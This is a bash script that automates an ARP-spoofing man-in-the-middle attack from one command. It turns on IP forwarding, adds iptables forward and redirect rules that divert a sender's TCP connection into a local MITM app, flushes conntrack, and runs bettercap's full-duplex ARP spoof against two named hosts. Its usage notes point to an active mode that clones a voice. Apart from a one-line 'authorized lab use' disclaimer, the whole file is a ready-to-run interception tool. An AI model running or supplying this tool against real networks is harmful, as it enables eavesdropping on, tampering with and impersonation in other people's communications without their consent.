#!/usr/bin/env bash
# =============================================================================
# spoof.sh — run the whole ARP-spoofing MITM setup from ONE terminal command.
#
# Authorized lab use only (your own / isolated network with a consenting peer).
#
# It: enables IP forwarding, adds the FORWARD-ACCEPT rule (Docker-safe), adds the
# iptables REDIRECT that diverts the sender's connection into the MITM app,
# flushes conntrack, then starts bettercap's ARP spoof. On Ctrl+C it restores
# everything automatically.
#
# Usage:
#   sudo ./spoof.sh <iface> <sender_ip> <receiver_ip> [port]
# Example:
#   sudo ./spoof.sh wlo1 10.156.170.31 10.156.170.176 12348
#
# Then, in ANOTHER terminal, run the MITM app:
#   ./run.sh mitm                                  # the GUI
#   # or the terminal version:
#   python3 live_mitm.py --receiver <receiver_ip>  # (--clone voice.wav for active)
# =============================================================================
set -u

IFACE="${1:-}"; SENDER="${2:-}"; RECEIVER="${3:-}"; PORT="${4:-12348}"

if [ -z "$IFACE" ] || [ -z "$SENDER" ] || [ -z "$RECEIVER" ]; then
  echo "usage: sudo $0 <iface> <sender_ip> <receiver_ip> [port]"
  echo "example: sudo $0 wlo1 10.156.170.31 10.156.170.176 12348"
  exit 1
fi
if [ "$(id -u)" -ne 0 ]; then
  echo "run me with sudo, e.g.  sudo $0 $IFACE $SENDER $RECEIVER $PORT"
  exit 1
fi

cleanup() {
  echo
  echo "[*] restoring the network ..."
  iptables -t nat -D PREROUTING -i "$IFACE" -p tcp --dport "$PORT" -j REDIRECT --to-port "$PORT" 2>/dev/null
  iptables -D FORWARD -i "$IFACE" -o "$IFACE" -j ACCEPT 2>/dev/null
  sysctl -w net.ipv4.ip_forward=0 >/dev/null 2>&1
  systemctl restart NetworkManager 2>/dev/null
  echo "[*] done — victims are back to normal."
}
trap cleanup EXIT INT TERM

echo "[*] IP forwarding on"
sysctl -w net.ipv4.ip_forward=1 >/dev/null

echo "[*] FORWARD ACCEPT on $IFACE (Docker-safe)"
iptables -I FORWARD -i "$IFACE" -o "$IFACE" -j ACCEPT

echo "[*] REDIRECT tcp/$PORT -> local MITM app"
iptables -t nat -A PREROUTING -i "$IFACE" -p tcp --dport "$PORT" -j REDIRECT --to-port "$PORT"

if command -v conntrack >/dev/null 2>&1; then
  conntrack -F >/dev/null 2>&1 && echo "[*] conntrack flushed (old flows re-evaluated)"
else
  echo "[!] 'conntrack' not installed — if the sender was already streaming, Stop→Start it."
fi

if ! command -v bettercap >/dev/null 2>&1; then
  echo "[!] bettercap not found. Install it (sudo apt install -y bettercap) or run your own"
  echo "    arpspoof. The iptables/forwarding above are already set."
  echo "[*] press Ctrl+C to restore the network."
  sleep infinity
fi

echo
echo "============================================================"
echo "  Now, in ANOTHER terminal, start the MITM app:"
echo "     cd $(pwd) && ./run.sh mitm        # GUI"
echo "     # or:  python3 live_mitm.py --receiver $RECEIVER"
echo "  On the SENDER, set Receiver IP = $RECEIVER (the REAL receiver),"
echo "  then Stop→Start the sender so a fresh connection hits the redirect."
echo "  Press Ctrl+C here to STOP the attack and restore the network."
echo "============================================================"
echo

bettercap -iface "$IFACE" -eval \
  "set arp.spoof.internal true; set arp.spoof.targets $SENDER,$RECEIVER; set arp.spoof.fullduplex true; arp.spoof on"
